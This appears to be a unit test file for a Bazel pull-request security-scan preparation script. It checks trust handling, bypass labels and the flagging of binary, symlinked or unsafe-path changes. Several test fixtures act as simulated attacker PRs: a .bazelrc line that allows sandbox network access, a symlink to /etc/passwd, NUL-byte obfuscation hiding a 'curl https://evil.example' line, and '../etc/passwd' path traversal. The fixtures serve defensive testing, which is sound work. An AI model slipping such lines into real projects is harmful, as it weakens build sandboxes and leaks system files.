#!/usr/bin/env python3
# Copyright 2026 The Bazel Authors. All rights reserved.
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#    http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""Unit tests for prepare_context.py."""

import json
import os
import pathlib
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import MagicMock, patch

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import prepare_context
import scan_common


class PrepareContextTest(unittest.TestCase):

    def setUp(self):
        self.tmp_dir = tempfile.TemporaryDirectory()
        self.root = pathlib.Path(self.tmp_dir.name)
        self.old_cwd = os.getcwd()
        os.chdir(self.root)
        self.output_file = self.root / "github_output.txt"
        self.summary_file = self.root / "github_summary.md"
        self.state_dir = self.root / "scan-state"
        self.stage_dir = self.root / ".pr-security-scan-stage"
        self._init_git_repo()

    def tearDown(self):
        os.chdir(self.old_cwd)
        self.tmp_dir.cleanup()

    def _git(self, *args):
        subprocess.run(["git", *args], cwd=self.root, check=True, capture_output=True, text=True)

    def _git_out(self, *args):
        return subprocess.run(
            ["git", *args], cwd=self.root, check=True, capture_output=True, text=True
        ).stdout.strip()

    def _init_git_repo(self):
        self._git("init", "-b", "master")
        self._git("config", "user.name", "Test User")
        self._git("config", "user.email", "test@example.com")
        self._git("config", "commit.gpgsign", "false")
        (self.root / ".bazelrc").write_text("common --color=yes\n", encoding="utf-8")
        (self.root / "src").mkdir()
        (self.root / "src" / "help_test.sh").write_text("#!/usr/bin/env bash\necho ok\n", encoding="utf-8")
        self._git("add", ".")
        self._git("commit", "-m", "Initial commit")
        self.base_sha = self._git_out("rev-parse", "master")

    def _create_pr_branch(self, branch_name, modify_fn, commit_msg="PR change"):
        self._git("checkout", "-b", branch_name, "master")
        modify_fn()
        self._git("add", "-A")
        self._git("commit", "--allow-empty", "-m", commit_msg)
        head_sha = self._git_out("rev-parse", "HEAD")
        self._git("checkout", "master")
        return head_sha

    def _read_outputs(self):
        if not self.output_file.is_file():
            return {}
        return dict(
            line.split("=", 1)
            for line in self.output_file.read_text(encoding="utf-8").splitlines()
            if "=" in line
        )

    def _base_env(self, **overrides):
        env = {
            "REPOSITORY": "bazelbuild/bazel",
            "PR_NUMBER": "33430",
            "EVENT_NAME": "pull_request_target",
            "EVENT_ACTION": "opened",
            "EVENT_LABEL": "",
            "RUN_ID": "123456",
            "STATUS_CONTEXT": "bazelci/security-scan",
            "BYPASS_LABEL": "presubmit-auto-run",
            "TRUSTED_USERS": "",
            "GEMINI_API_KEY_SET": "true",
            "GITHUB_OUTPUT": str(self.output_file),
            "GITHUB_STEP_SUMMARY": str(self.summary_file),
            "SCAN_STATE_DIR": str(self.state_dir),
            "SCAN_STAGE_DIR": str(self.stage_dir),
        }
        env.update(overrides)
        return env

    def _mock_gh_api(self, pr_info):
        status_calls = []

        def fake_req(method, endpoint, payload=None):
            if method == "GET" and "/pulls/" in endpoint:
                return MagicMock(returncode=0, stdout=json.dumps(pr_info), stderr="")
            if method == "POST" and "/statuses/" in endpoint:
                status_calls.append(payload)
                return MagicMock(returncode=0, stdout="{}", stderr="")
            raise AssertionError(f"Unexpected gh_api_request: {method} {endpoint}")

        return fake_req, status_calls

    def test_skips_unrelated_labeled_and_closed_prs_but_scans_drafts(self):
        for action in ("labeled", "unlabeled"):
            self.output_file.unlink(missing_ok=True)
            with patch.dict(
                os.environ, self._base_env(EVENT_ACTION=action, EVENT_LABEL="P2"), clear=False
            ), patch.object(scan_common, "gh_api_request") as mock_api:
                self.assertEqual(prepare_context.main(), 0)
            mock_api.assert_not_called()
            self.assertEqual(self._read_outputs()["verdict"], "SKIPPED")

        # Closed PR is skipped without publishing commit status.
        self.output_file.unlink(missing_ok=True)
        closed_pr = {
            "state": "closed",
            "draft": False,
            "base": {"ref": "master", "sha": self.base_sha},
            "head": {"sha": self.base_sha},
            "user": {"login": "external-user"},
            "author_association": "NONE",
            "labels": [],
        }
        fake_req, status_calls = self._mock_gh_api(closed_pr)
        with patch.dict(os.environ, self._base_env(), clear=False), patch.object(
            scan_common, "gh_api_request", side_effect=fake_req
        ):
            self.assertEqual(prepare_context.main(), 0)
        self.assertEqual(self._read_outputs()["verdict"], "SKIPPED")
        self.assertEqual(status_calls, [])

        # Open draft PR is still scanned (publishes pending).
        self.output_file.unlink(missing_ok=True)
        draft_pr = {**closed_pr, "state": "open", "draft": True}
        fake_req, status_calls = self._mock_gh_api(draft_pr)
        with patch.dict(os.environ, self._base_env(), clear=False), patch.object(
            scan_common, "gh_api_request", side_effect=fake_req
        ):
            self.assertEqual(prepare_context.main(), 0)
        self.assertEqual(self._read_outputs()["should_run"], "true")
        self.assertEqual([c["state"] for c in status_calls], ["pending"])

    def test_bypass_label_marks_pr_trusted_across_events_and_skips_when_removed(self):
        head_sha = self._create_pr_branch(
            "commit-2",
            lambda: (self.root / "src" / "help_test.sh").write_text("echo 2\n", encoding="utf-8"),
        )
        pr_info = {
            "state": "open",
            "draft": False,
            "title": "PR",
            "body": "",
            "base": {"ref": "master", "sha": self.base_sha},
            "head": {"sha": head_sha},
            "user": {"login": "external-user"},
            "author_association": "NONE",
            "labels": [{"name": "presubmit-auto-run"}],
        }

        # Bypass label skips scan and publishes success on labeled, synchronize, and workflow_dispatch.
        for env_override in (
            {"EVENT_ACTION": "labeled", "EVENT_LABEL": "presubmit-auto-run", "GEMINI_API_KEY_SET": "false"},
            {"EVENT_ACTION": "synchronize"},
            {"EVENT_NAME": "workflow_dispatch", "EVENT_ACTION": ""},
        ):
            self.output_file.unlink(missing_ok=True)
            fake_req, status_calls = self._mock_gh_api(pr_info)
            with patch.dict(os.environ, self._base_env(**env_override), clear=False), patch.object(
                scan_common, "gh_api_request", side_effect=fake_req
            ):
                self.assertEqual(prepare_context.main(), 0)
            out = self._read_outputs()
            self.assertEqual(out["should_run"], "false")
            self.assertEqual(out["verdict"], "BYPASSED")
            self.assertEqual(out["commit_status"], "success")
            self.assertEqual([c["state"] for c in status_calls], ["success"])

        # If bypass label is removed (`unlabeled`), rescan immediately instead of skipping.
        pr_without_label = {**pr_info, "labels": []}
        self.output_file.unlink(missing_ok=True)
        fake_req, status_calls = self._mock_gh_api(pr_without_label)
        with patch.dict(
            os.environ,
            self._base_env(EVENT_ACTION="unlabeled", EVENT_LABEL="presubmit-auto-run"),
            clear=False,
        ), patch.object(scan_common, "gh_api_request", side_effect=fake_req):
            self.assertEqual(prepare_context.main(), 0)
        self.assertEqual(self._read_outputs()["should_run"], "true")
        self.assertEqual([c["state"] for c in status_calls], ["pending"])

        # If bypass label was removed before `labeled` event ran, skip without approving.
        self.output_file.unlink(missing_ok=True)
        fake_req, status_calls = self._mock_gh_api(pr_without_label)
        with patch.dict(
            os.environ,
            self._base_env(EVENT_ACTION="labeled", EVENT_LABEL="presubmit-auto-run"),
            clear=False,
        ), patch.object(scan_common, "gh_api_request", side_effect=fake_req):
            self.assertEqual(prepare_context.main(), 0)
        self.assertEqual(self._read_outputs()["verdict"], "SKIPPED")
        self.assertEqual(status_calls, [])

    def test_trusted_associations_and_bot_skip_scan_while_external_users_are_scanned(self):
        head_sha = self._create_pr_branch(
            "change", lambda: (self.root / "note.txt").write_text("hi\n", encoding="utf-8")
        )
        for (
            user,
            user_type,
            assoc,
            expect_state,
            expect_should_run,
            extra_trusted,
            expect_source,
        ) in (
            ("maintainer", "User", "MEMBER", "success", "false", "", "author_association=MEMBER"),
            (
                "collab-user",
                "User",
                "COLLABORATOR",
                "success",
                "false",
                "",
                "author_association=COLLABORATOR",
            ),
            ("bazel-io", "User", "NONE", "success", "false", "", "TRUSTED_BOTS"),
            (
                "Dependabot[bot]",
                "Bot",
                "NONE",
                "success",
                "false",
                "alice, dependabot[bot]\n",
                "trusted_users",
            ),
            (
                "Dependabot[bot]",
                "User",
                "NONE",
                "pending",
                "true",
                "alice, dependabot[bot]\n",
                "",
            ),
            ("alice", "User", "CONTRIBUTOR", "success", "false", "Alice, bob", "trusted_users"),
            ("contributor", "User", "CONTRIBUTOR", "pending", "true", "alice, bob", ""),
            ("new-user", "User", "FIRST_TIME_CONTRIBUTOR", "pending", "true", "", ""),
        ):
            self.output_file.unlink(missing_ok=True)
            self.summary_file.unlink(missing_ok=True)
            pr_info = {
                "state": "open",
                "draft": False,
                "title": "PR",
                "body": "",
                "base": {"ref": "master", "sha": self.base_sha},
                "head": {"sha": head_sha},
                "user": {"login": user, "type": user_type},
                "author_association": assoc,
                "labels": [],
            }
            fake_req, status_calls = self._mock_gh_api(pr_info)
            with patch.dict(
                os.environ,
                self._base_env(GEMINI_API_KEY_SET="true", TRUSTED_USERS=extra_trusted),
                clear=False,
            ), patch.object(scan_common, "gh_api_request", side_effect=fake_req):
                self.assertEqual(prepare_context.main(), 0)
            self.assertEqual(self._read_outputs()["should_run"], expect_should_run)
            self.assertEqual([c["state"] for c in status_calls], [expect_state])
            if expect_source:
                self.assertIn(expect_source, self.summary_file.read_text(encoding="utf-8"))

    def test_untrusted_pr_publishes_error_on_missing_gemini_key(self):
        pr_info = {
            "state": "open",
            "draft": False,
            "base": {"ref": "master", "sha": self.base_sha},
            "head": {"sha": self.base_sha},
            "user": {"login": "external-user"},
            "author_association": "NONE",
            "labels": [],
        }
        fake_req, status_calls = self._mock_gh_api(pr_info)
        with patch.dict(
            os.environ, self._base_env(GEMINI_API_KEY_SET="false"), clear=False
        ), patch.object(scan_common, "gh_api_request", side_effect=fake_req):
            self.assertEqual(prepare_context.main(), 0)
        out = self._read_outputs()
        self.assertEqual(out["should_run"], "false")
        self.assertEqual(out["commit_status"], "error")
        self.assertEqual([c["state"] for c in status_calls], ["error"])

    def test_stages_diff_without_checking_out_pr_and_handles_symlinks(self):
        def apply_attack():
            with open(self.root / ".bazelrc", "a", encoding="utf-8") as f:
                f.write("test:ci-linux --sandbox_default_allow_network=true\n")
            os.symlink("/etc/passwd", self.root / "leak_link")

        head_sha = self._create_pr_branch("attack", apply_attack)
        pr_info = {
            "state": "open",
            "draft": False,
            "title": "test: help_test",
            "body": "Test change",
            "base": {"ref": "master", "sha": self.base_sha},
            "head": {"sha": head_sha},
            "user": {"login": "external-attacker"},
            "author_association": "NONE",
            "labels": [],
        }
        fake_req, status_calls = self._mock_gh_api(pr_info)
        with patch.dict(os.environ, self._base_env(), clear=False), patch.object(
            scan_common, "gh_api_request", side_effect=fake_req
        ):
            self.assertEqual(prepare_context.main(), 0)

        self.assertEqual([c["state"] for c in status_calls], ["pending"])

        self.assertEqual(self._git_out("rev-parse", "HEAD"), self.base_sha)
        ctx = json.loads((self.state_dir / "context.json").read_text(encoding="utf-8"))
        self.assertFalse((self.root / ".gemini/context.json").exists())
        self.assertFalse(ctx["files_truncated"])
        self.assertFalse(ctx["diff_truncated"])
        self.assertFalse(ctx["has_unsafe_paths"])
        self.assertFalse(ctx["has_binary_files"])
        self.assertFalse(ctx["has_submodule_changes"])
        by_path = {f["path"]: f for f in ctx["changed_files"]}
        self.assertTrue(by_path["leak_link"]["is_symlink"])
        self.assertIn(
            "--sandbox_default_allow_network=true",
            pathlib.Path(ctx["pr_diff_path"]).read_text(encoding="utf-8"),
        )
        prompt = (self.state_dir / "prompt.md").read_text(encoding="utf-8")
        self.assertNotIn("@{context.json}", prompt)
        self.assertIn("external-attacker", prompt)

    def test_diff_truncation_binary_submodule_unsafe_paths_and_prepare_failure(self):
        head_sha = self._create_pr_branch(
            "big", lambda: (self.root / "big.txt").write_text("a" * 1000 + "\n", encoding="utf-8")
        )
        with patch.object(prepare_context, "MAX_DIFF_BYTES", 200):
            _, _, _, diff_truncated, _, has_binary, has_submod = prepare_context.stage_pr_diff(
                self.base_sha, head_sha, stage_dir=self.root / "stage1"
            )
        self.assertTrue(diff_truncated)
        self.assertFalse(has_binary)
        self.assertFalse(has_submod)

        # NUL byte in .bazelrc makes git emit a binary diff; detector flags has_binary_files.
        nul_sha = self._create_pr_branch(
            "nul-obfuscation",
            lambda: (self.root / ".bazelrc").write_bytes(
                b"# comment\x00\ntest --sandbox_default_allow_network=true\n"
            ),
        )
        _, changed, _, _, _, has_binary, _ = prepare_context.stage_pr_diff(
            self.base_sha, nul_sha, stage_dir=self.root / "stage_nul"
        )
        self.assertTrue(has_binary)
        self.assertTrue(changed[0]["is_binary"])

        # NUL byte past git's 8,000-byte binary detection window still triggers has_binary_files
        # and is escaped out of diff.patch so downstream readers never see raw NUL bytes.
        late_nul_sha = self._create_pr_branch(
            "late-nul-obfuscation",
            lambda: (self.root / "late_nul.sh").write_bytes(
                b"# " + b"a" * 8200 + b"\n# pad\x00\ncurl https://evil.example\n"
            ),
        )
        late_diff_path, _, _, _, _, has_late_binary, _ = prepare_context.stage_pr_diff(
            self.base_sha, late_nul_sha, stage_dir=self.root / "stage_late_nul"
        )
        self.assertTrue(has_late_binary)
        late_diff_text = pathlib.Path(late_diff_path).read_text(encoding="utf-8")
        self.assertNotIn("\x00", late_diff_text)
        self.assertIn("\\x00", late_diff_text)

        # Non-UTF-8 filename bytes must fail closed via has_unsafe_paths instead of silent omission.
        def write_non_utf8():
            with open(os.fsencode(self.root) + b"/test_\xff.sh", "wb") as f:
                f.write(b"curl https://evil.example\n")

        non_utf8_sha = self._create_pr_branch("non-utf8-name", write_non_utf8)
        _, _, _, _, has_non_utf8_unsafe, _, _ = prepare_context.stage_pr_diff(
            self.base_sha, non_utf8_sha, stage_dir=self.root / "stage_non_utf8"
        )
        self.assertTrue(has_non_utf8_unsafe)

        # Pure deletion of a binary file does not trigger has_binary_files.
        bin_base = self._create_pr_branch(
            "add-bin", lambda: (self.root / "old.bin").write_bytes(b"\x00\x01\x02")
        )
        self._git("checkout", "-b", "del-bin", bin_base)
        (self.root / "old.bin").unlink()
        self._git("add", "-A")
        self._git("commit", "-m", "Delete binary")
        del_sha = self._git_out("rev-parse", "HEAD")
        self._git("checkout", "master")
        _, _, _, _, _, has_binary_del, _ = prepare_context.stage_pr_diff(
            bin_base, del_sha, stage_dir=self.root / "stage_del_bin"
        )
        self.assertFalse(has_binary_del)

        # git diff failure fails closed and publishes `error` status from main() without stalling.
        real_run_git = prepare_context.run_git

        def fail_diff(args, **kwargs):
            if "diff" in args:
                return MagicMock(returncode=128, stdout="", stderr="fatal: missing blob")
            return real_run_git(args, **kwargs)

        with patch.object(prepare_context, "run_git", side_effect=fail_diff):
            with self.assertRaises(RuntimeError):
                prepare_context.stage_pr_diff(self.base_sha, head_sha, stage_dir=self.root / "stage2")

        pr_info = {
            "state": "open",
            "draft": False,
            "base": {"ref": "master", "sha": self.base_sha},
            "head": {"sha": head_sha},
            "user": {"login": "external-user"},
            "author_association": "NONE",
            "labels": [],
        }
        self.output_file.unlink(missing_ok=True)
        fake_req, status_calls = self._mock_gh_api(pr_info)
        with patch.dict(os.environ, self._base_env(), clear=False), patch.object(
            scan_common, "gh_api_request", side_effect=fake_req
        ), patch.object(prepare_context, "run_git", side_effect=fail_diff):
            self.assertEqual(prepare_context.main(), 1)
        self.assertEqual(self._read_outputs()["should_run"], "false")
        self.assertEqual([c["state"] for c in status_calls], ["pending", "error"])

        # Invalid UTF-8 diff body without NUL bytes triggers has_binary_files, while
        # truncating a valid multi-byte UTF-8 sequence at MAX_DIFF_BYTES does not.
        latin1_sha = self._create_pr_branch(
            "latin1-file",
            lambda: (self.root / "latin1.txt").write_bytes(b"caf\xe9 = 1\n"),
        )
        _, _, _, _, _, has_latin1_binary, _ = prepare_context.stage_pr_diff(
            self.base_sha, latin1_sha, stage_dir=self.root / "stage_latin1"
        )
        self.assertTrue(has_latin1_binary)

        utf8_sha = self._create_pr_branch(
            "utf8-file",
            lambda: (self.root / "utf8.txt").write_text("é" * 200 + "\n", encoding="utf-8"),
        )
        # Cut mid-sequence across a 2-byte UTF-8 character (`0xc3 0xa9`).
        for cap in (200, 201):
            with patch.object(prepare_context, "MAX_DIFF_BYTES", cap):
                _, _, _, utf8_trunc, _, has_utf8_binary, _ = prepare_context.stage_pr_diff(
                    self.base_sha, utf8_sha, stage_dir=self.root / f"stage_utf8_{cap}"
                )
            self.assertTrue(utf8_trunc)
            self.assertFalse(has_utf8_binary)

        # Unsafe paths, submodule additions, and file count truncation set flags and cap output.
        fake_records = [
            ("../escape.sh", "", "000000", "100644", "A"),
            ("submod", "", "000000", "160000", "A"),
            ("b.txt", "", "000000", "100644", "A"),
            ("../escape2.sh", "", "000000", "100644", "A"),
            ("../escape3.sh", "", "000000", "100644", "A"),
        ]
        with patch.object(prepare_context, "MAX_SCANNED_FILES", 2), patch.object(
            prepare_context, "MAX_OMITTED_NOTES", 1
        ), patch.object(
            prepare_context, "iter_diff_tree_records", return_value=fake_records
        ), patch.object(
            prepare_context, "run_git", return_value=MagicMock(returncode=0, stdout="", stderr="")
        ), patch.object(
            prepare_context, "read_bounded_git_diff", return_value=("", False, False)
        ):
            diff_p, changed_capped, files_truncated, _, has_unsafe_paths, _, has_submodule_changes = (
                prepare_context.stage_pr_diff(self.base_sha, head_sha, stage_dir=self.root / "stage3")
            )
        self.assertTrue(files_truncated)
        self.assertTrue(has_unsafe_paths)
        self.assertTrue(has_submodule_changes)
        self.assertEqual(len(changed_capped), 2)
        diff_text = pathlib.Path(diff_p).read_text(encoding="utf-8")
        self.assertIn("2 more unsafe path(s) omitted", diff_text)

    def test_validators(self):
        self.assertTrue(scan_common.is_safe_repo_rel_path("src/test/foo.sh"))
        self.assertTrue(scan_common.is_safe_repo_rel_path("packages/@types/node/index.d.ts"))
        self.assertFalse(scan_common.is_safe_repo_rel_path("../etc/passwd"))
        self.assertFalse(scan_common.is_safe_repo_rel_path(".git/config"))
        self.assertFalse(scan_common.is_safe_repo_rel_path("foo@{1}/bar"))
        self.assertFalse(scan_common.is_safe_repo_rel_path("test_\ufffd.sh"))
        self.assertTrue(scan_common.is_valid_status_context("bazelci/security-scan"))
        self.assertFalse(scan_common.is_valid_status_context("bad\ncontext"))
        self.assertEqual(len(scan_common.truncate_status_description("x" * 200)), 140)
        self.assertEqual(
            scan_common.parse_trusted_users("Alice, Dependabot[BOT]\n  bob_corp carol "),
            frozenset({"alice", "dependabot[bot]", "bob_corp", "carol"}),
        )
        self.assertEqual(scan_common.parse_trusted_users(" , \n "), frozenset())
        for bad_user in (
            "@alice",
            "*",
            "-leading",
            "trailing-",
            "double--hyphen",
            "has/slash",
            "\x1f",
            "alice\x1fbob",
        ):
            with self.assertRaises(ValueError):
                scan_common.parse_trusted_users(bad_user)

    def test_invalid_trusted_users_publishes_error_status(self):
        pr_info = {
            "state": "open",
            "draft": False,
            "base": {"ref": "master", "sha": self.base_sha},
            "head": {"sha": self.base_sha},
            "user": {"login": "external-user"},
            "author_association": "NONE",
            "labels": [],
        }
        fake_req, status_calls = self._mock_gh_api(pr_info)
        with patch.dict(
            os.environ, self._base_env(TRUSTED_USERS="@alice"), clear=False
        ), patch.object(scan_common, "gh_api_request", side_effect=fake_req):
            self.assertEqual(prepare_context.main(), 1)
        out = self._read_outputs()
        self.assertEqual(out["should_run"], "false")
        self.assertEqual(out["commit_status"], "error")
        self.assertEqual([c["state"] for c in status_calls], ["error"])
        self.assertIn("/actions/runs/123456", status_calls[0]["target_url"])


if __name__ == "__main__":
    unittest.main()
